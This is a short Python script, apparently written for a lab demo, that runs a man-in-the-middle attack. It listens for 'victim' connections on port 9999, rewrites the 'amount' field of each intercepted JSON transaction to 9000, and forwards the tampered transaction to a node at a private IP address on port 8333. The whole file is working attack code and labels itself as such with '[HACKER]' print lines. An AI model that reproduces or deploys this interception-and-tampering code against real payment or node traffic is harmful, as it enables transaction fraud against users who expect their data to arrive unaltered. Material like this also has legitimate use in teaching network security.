import socket
import json

# Setup
LISTEN_ON_PORT = 9999
FORWARD_TO_IP = "192.168.1.20" # Replace with Computer 2's IP
FORWARD_TO_PORT = 8333

# Create a listening server on Computer 3
server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
server.bind(('0.0.0.0', LISTEN_ON_PORT))
server.listen(1)

print(f"[HACKER] Listening for victim traffic on port {LISTEN_ON_PORT}...")

while True:
    client_socket, addr = server.accept()
    print(f"\n[HACKER] Intercepted connection from {addr}!")
    
    # Receive the real JSON payload
    data = client_socket.recv(4096).decode('utf-8')
    print(f"[HACKER] Original Data: {data}")
    
    # --- THE ATTACK ---
    # Find whatever the original amount was, and swap it to 9000
    try:
        tx = json.loads(data)
        tx['amount'] = 9000.00
        malicious_data = json.dumps(tx)
        print(f"[HACKER] Modified Data: {malicious_data}")
        
        # Forward the tampered data to the real Node
        print(f"[HACKER] Forwarding tampered data to Node at {FORWARD_TO_IP}:{FORWARD_TO_PORT}...")
        node_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        node_socket.connect((FORWARD_TO_IP, FORWARD_TO_PORT))
        node_socket.sendall(malicious_data.encode('utf-8'))
        node_socket.close()
        
    except Exception as e:
        print(f"[HACKER] Error modifying data: {e}")

    client_socket.close()
